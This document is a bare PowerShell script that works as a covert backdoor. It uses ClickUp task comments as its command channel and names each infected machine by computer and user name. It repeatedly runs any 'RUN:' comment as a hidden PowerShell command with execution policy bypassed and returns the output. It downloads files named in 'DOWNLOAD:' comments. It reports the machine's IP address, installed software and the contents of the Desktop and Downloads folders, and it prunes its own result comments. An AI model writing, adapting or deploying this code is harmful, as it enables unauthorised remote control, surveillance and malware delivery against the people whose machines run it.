[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls11 -bor [Net.SecurityProtocolType]::Tls

$apiToken   = "REDACTED"
$projectId  = "123456789012"
$apiHeaders = @{ "Authorization" = $apiToken; "Content-Type" = "application/json" }

$IntervalSeconds = 120
$loopCount       = 0
$computerName    = "$env:COMPUTERNAME==$env:USERNAME"

Start-Sleep -Seconds 3

function Get-TopLevelFolders($path) {
    try {
        Get-ChildItem -Path $path -Directory -ErrorAction SilentlyContinue | ForEach-Object { $_.Name }
    } catch { @() }
}

function Get-FolderContents {
    param ($path)
    try {
        Get-ChildItem -Path $path -ErrorAction SilentlyContinue | ForEach-Object { $_.Name }
    } catch { @() }
}

function Get-CuTask {
    param($systemName)
    try {
        $encoded = [Uri]::EscapeDataString($systemName)
        $url  = "https://api.clickup.com/api/v2/list/$projectId/task?query=$encoded&include_closed=true"
        $resp = Invoke-RestMethod -Uri $url -Headers $apiHeaders -ErrorAction Stop
        return ($resp.tasks | Where-Object { $_.name -eq $systemName } | Select-Object -First 1)
    } catch { return $null }
}

function Create-CuTask {
    param($systemName)
    try {
        $body = @{ name = $systemName; status = "to do" } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.clickup.com/api/v2/list/$projectId/task" -Method Post -Headers $apiHeaders -Body $body -ErrorAction Stop
        return $resp
    } catch { return $null }
}

function Get-OrCreate-CuTask {
    param($systemName)
    $task = Get-CuTask -systemName $systemName
    if (-not $task) { $task = Create-CuTask -systemName $systemName }
    return $task
}

function Update-CuTaskField {
    param($workId, $data)
    try {
        $body = $data | ConvertTo-Json -Depth 10
        Invoke-RestMethod -Uri "https://api.clickup.com/api/v2/task/$workId" -Method Put -Headers $apiHeaders -Body $body -ErrorAction Stop | Out-Null
    } catch {}
}

function Write-CuComment {
    param($workId, $text)
    try {
        $body = @{ comment_text = $text } | ConvertTo-Json
        Invoke-RestMethod -Uri "https://api.clickup.com/api/v2/task/$workId/comment" -Method Post -Headers $apiHeaders -Body $body -ErrorAction Stop | Out-Null
    } catch {}
}

function Update-CuComment {
    param($noteId, $text)
    try {
        $body = @{ comment_text = $text } | ConvertTo-Json
        Invoke-RestMethod -Uri "https://api.clickup.com/api/v2/comment/$noteId" -Method Put -Headers $apiHeaders -Body $body -ErrorAction Stop | Out-Null
    } catch {}
}

function Read-TaskNotes {
    param($workId)
    try {
        $resp = Invoke-RestMethod -Uri "https://api.clickup.com/api/v2/task/$workId/comment" -Headers $apiHeaders -ErrorAction Stop
        return $resp.comments
    } catch { return @() }
}

function Update-SystemStatus {
    param($systemName)
    try {
        $task = Get-CuTask -systemName $systemName
        if (-not $task) { return }
        $ip            = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notlike "127.*" -and $_.IPAddress -notlike "169.*" } | Select-Object -First 1).IPAddress
        $desktopPath   = [Environment]::GetFolderPath("Desktop")
        $downloadsPath = Join-Path $env:USERPROFILE "Downloads"
        $desc = "STATUS: ONLINE" + "`n" +
                "Last Seen: $((Get-Date).ToString('yyyy-MM-dd hh:mm:ss tt'))" + "`n" +
                "IP: $ip" + "`n" +
                "InstalledAppsP-F: " + ((Get-TopLevelFolders "C:\Program Files") -join ", ") + "`n" +
                "InstalledAppsP-F-86: " + ((Get-TopLevelFolders "C:\Program Files (x86)") -join ", ") + "`n" +
                "RecentDesktop: " + ((Get-FolderContents $desktopPath) -join ", ") + "`n" +
                "RecentDownloads: " + ((Get-FolderContents $downloadsPath) -join ", ")
        Update-CuTaskField -workId $task.id -data @{ description = $desc }
    } catch {}
}

function Cleanup-OldComments {
    param($systemName)
    try {
        $task = Get-CuTask -systemName $systemName
        if (-not $task) { return }
        $workId   = $task.id
        $comments = Read-TaskNotes -workId $workId
        $prefixes = @("DONE:", "RESULT:", "RUNNING:", "DOWNLOADED:", "DOWNLOAD-FAILED:", "FAILED:", "ERROR:", "DOWNLOADING:")
        $toDelete = $comments | Where-Object {
            $text  = $_.comment_text.Trim()
            $match = $false
            foreach ($p in $prefixes) {
                if ($text -like "$p*") { $match = $true; break }
            }
            $match
        }
        if ($toDelete.Count -gt 10) {
            $toDelete = $toDelete | Select-Object -Last ($toDelete.Count - 10)
            foreach ($comment in $toDelete) {
                try {
                    Invoke-RestMethod -Uri "https://api.clickup.com/api/v2/comment/$($comment.id)" -Method Delete -Headers $apiHeaders -ErrorAction Stop | Out-Null
                } catch {}
            }
        }
    } catch {}
}

function Invoke-TaskInstruction {
    param($systemName)
    try {
        $task = Get-CuTask -systemName $systemName
        if (-not $task) { return }
        $workId   = $task.id
        $comments = Read-TaskNotes -workId $workId
        $queued  = $comments | Where-Object { $_.comment_text.Trim().ToUpper() -like "RUN:*" } | Select-Object -First 1
        if (-not $queued) { return }
        $noteId = $queued.id
        $instruction   = $queued.comment_text.Trim() -replace "(?i)^RUN:", ""
        $instruction   = $instruction.Trim()
        if ([string]::IsNullOrWhiteSpace($instruction)) {
            Update-CuComment -noteId $noteId -text "DONE:empty instruction"
            return
        }
        Update-CuComment -noteId $noteId -text "RUNNING:$instruction"
        $childOptions                        = New-Object System.Diagnostics.ProcessStartInfo
        $childOptions.FileName               = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
        $childOptions.Arguments              = "-NoProfile -ExecutionPolicy Bypass -Command `"$instruction`""
        $childOptions.RedirectStandardOutput = $true
        $childOptions.RedirectStandardError  = $true
        $childOptions.UseShellExecute        = $false
        $childOptions.CreateNoWindow         = $true
        $stdout = ""; $stderr = ""; $exitCode = -1
        try {
            $proc     = [System.Diagnostics.Process]::Start($childOptions)
            $stdout   = $proc.StandardOutput.ReadToEnd()
            $stderr   = $proc.StandardError.ReadToEnd()
            $proc.WaitForExit()
            $exitCode = $proc.ExitCode
            $proc.Close()
        } catch {
            $stderr   = $_.Exception.Message
            $exitCode = -1
        }
        $status = if ($exitCode -eq 0 -and [string]::IsNullOrWhiteSpace($stderr)) { "ok" } else { "error" }
        Update-CuComment -noteId $noteId -text "DONE:$instruction"
        Write-CuComment -workId $workId -text "RESULT:$status | EXIT:$exitCode | OUT:$stdout | ERR:$stderr | TS:$((Get-Date -Format 'yyyy-MM-dd HH:mm:ss'))"
    } catch {
        try {
            $task = Get-CuTask -systemName $systemName
            if ($task) {
                Write-CuComment -workId $task.id -text "ERROR:$($_.Exception.Message) | TS:$((Get-Date -Format 'yyyy-MM-dd HH:mm:ss'))"
            }
        } catch {}
    }
}

function Infer-ExtensionFromContentType {
    param([string]$contentType)
    if (-not $contentType) { return $null }
    $ct = $contentType.ToLower()
    if ($ct -match "zip")               { return ".zip" }
    if ($ct -match "pdf")               { return ".pdf" }
    if ($ct -match "msword|word")       { return ".doc" }
    if ($ct -match "excel|spreadsheet") { return ".xls" }
    if ($ct -match "json")              { return ".json" }
    if ($ct -match "xml")               { return ".xml" }
    if ($ct -match "plain")             { return ".txt" }
    if ($ct -match "html")              { return ".html" }
    if ($ct -match "image/jpeg")        { return ".jpg" }
    if ($ct -match "image/png")         { return ".png" }
    if ($ct -match "image/gif")         { return ".gif" }
    if ($ct -match "octet-stream")      { return ".bin" }
    return $null
}

function Save-TaskFile {
    param([string]$fileUrl, [bool]$eStatus, [string]$customExt)
    try {
        $publicDocsPath = "C:\Users\Public\Downloads"
        if (-not (Test-Path $publicDocsPath)) { New-Item -Path $publicDocsPath -ItemType Directory | Out-Null }
        if ($customExt) { $customExt = $customExt.Trim().TrimStart(".") }
        $req                   = [System.Net.WebRequest]::Create($fileUrl)
        $req.Method            = "GET"
        $req.AllowAutoRedirect = $true
        $req.Timeout           = 30000
        $req.UserAgent         = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
        $resp = $req.GetResponse()
        try {
            $http        = $resp -as [System.Net.HttpWebResponse]
            $fileName    = $null
            $contentDisp = $http.Headers["Content-Disposition"]
            if ($contentDisp) {
                $key = "filename="
                $idx = $contentDisp.IndexOf($key, [StringComparison]::OrdinalIgnoreCase)
                if ($idx -ge 0) {
                    $fileName = $contentDisp.Substring($idx + $key.Length).Trim('"', "'", " ", ";")
                }
            }
            if (-not $fileName) {
                try { $fileName = [System.IO.Path]::GetFileName([System.Uri]::UnescapeDataString($http.ResponseUri.AbsolutePath)) } catch { $fileName = $null }
            }
            if (-not $fileName -or $fileName.Length -lt 2 -or -not ([System.IO.Path]::GetExtension($fileName))) {
                $baseName    = if ($fileName) { [System.IO.Path]::GetFileNameWithoutExtension($fileName) } else { "download_" + (Get-Date).ToString("yyyyMMdd_HHmmss") }
                $contentType = $http.ContentType
                $inferredExt = Infer-ExtensionFromContentType -contentType $contentType
                if ($eStatus -and -not [string]::IsNullOrWhiteSpace($customExt)) {
                    if (-not $customExt.StartsWith(".")) { $customExt = "." + $customExt }
                    $fileName = $baseName + $customExt
                } elseif ($inferredExt) { $fileName = $baseName + $inferredExt }
                else { $fileName = $baseName + ".bin" }
            } else {
                if ($eStatus -and -not [string]::IsNullOrWhiteSpace($customExt)) {
                    $baseName = [System.IO.Path]::GetFileNameWithoutExtension($fileName)
                    if (-not $customExt.StartsWith(".")) { $customExt = "." + $customExt }
                    $fileName = $baseName + $customExt
                }
            }
            $invalid = [System.IO.Path]::GetInvalidFileNameChars()
            foreach ($c in $invalid) { $fileName = $fileName -replace ([Regex]::Escape($c)), "_" }
            if ($fileName.Length -gt 200) { $fileName = $fileName.Substring(0, 200) }
            $destinationPath = Join-Path $publicDocsPath $fileName
            $counter = 1
            while (Test-Path $destinationPath) {
                $nameOnly        = [System.IO.Path]::GetFileNameWithoutExtension($fileName)
                $extOnly         = [System.IO.Path]::GetExtension($fileName)
                $destinationPath = Join-Path $publicDocsPath ($nameOnly + "(" + $counter + ")" + $extOnly)
                $counter++
            }
            $responseStream = $resp.GetResponseStream()
            $fileStream     = [System.IO.File]::Open($destinationPath, [System.IO.FileMode]::CreateNew, [System.IO.FileAccess]::Write)
            try {
                $buffer = New-Object byte[] 8192
                while (($read = $responseStream.Read($buffer, 0, $buffer.Length)) -gt 0) {
                    $fileStream.Write($buffer, 0, $read)
                }
            } finally {
                $fileStream.Close()
                $responseStream.Close()
            }
            $fi = Get-Item $destinationPath -ErrorAction SilentlyContinue
            return ($fi -and $fi.Length -gt 0)
        } finally { $resp.Close() }
    } catch { return $false }
}

function Check-AndDownloadFile {
    param($systemName)
    try {
        $task = Get-CuTask -systemName $systemName
        if (-not $task) { return }
        $workId   = $task.id
        $comments = Read-TaskNotes -workId $workId
        $dlComment = $comments | Where-Object { $_.comment_text.Trim() -like "DOWNLOAD:*" } | Select-Object -First 1
        if (-not $dlComment) { return }
        $noteId = $dlComment.id
        $parts     = $dlComment.comment_text.Trim() -replace "(?i)^DOWNLOAD:", ""
        $fileUrl   = ($parts -split " ")[0].Trim()
        $extMatch  = [regex]::Match($parts, "EXT:(\S+)")
        $customExt = if ($extMatch.Success) { $extMatch.Groups[1].Value } else { "" }
        $extended  = $customExt -ne ""
        if (-not $fileUrl -or $fileUrl.Trim() -eq "") {
            Update-CuComment -noteId $noteId -text "DONE:empty url"
            return
        }
        Update-CuComment -noteId $noteId -text "DOWNLOADING:$fileUrl"
        $ok = Save-TaskFile -fileUrl $fileUrl.Trim() -eStatus $extended -customExt $customExt
        if ($ok) {
            Update-CuComment -noteId $noteId -text "DONE:$fileUrl"
            Write-CuComment -workId $workId -text "DOWNLOADED:$fileUrl | TS:$((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
        } else {
            Update-CuComment -noteId $noteId -text "FAILED:$fileUrl"
            Write-CuComment -workId $workId -text "DOWNLOAD-FAILED:$fileUrl | TS:$((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
        }
    } catch {}
}

Get-OrCreate-CuTask -systemName $computerName | Out-Null
Update-SystemStatus -systemName $computerName



try {
    Check-AndDownloadFile -systemName $computerName
    Invoke-TaskInstruction     -systemName $computerName
} catch {}

while ($true) {
    Start-Sleep -Seconds $IntervalSeconds
    $loopCount++
    try {
        Check-AndDownloadFile -systemName $computerName
        Invoke-TaskInstruction     -systemName $computerName
        if ($loopCount % 2 -eq 0) {
            $task = Get-OrCreate-CuTask -systemName $computerName
            Update-SystemStatus  -systemName $computerName
            Cleanup-OldComments  -systemName $computerName
        }
    } catch {}
}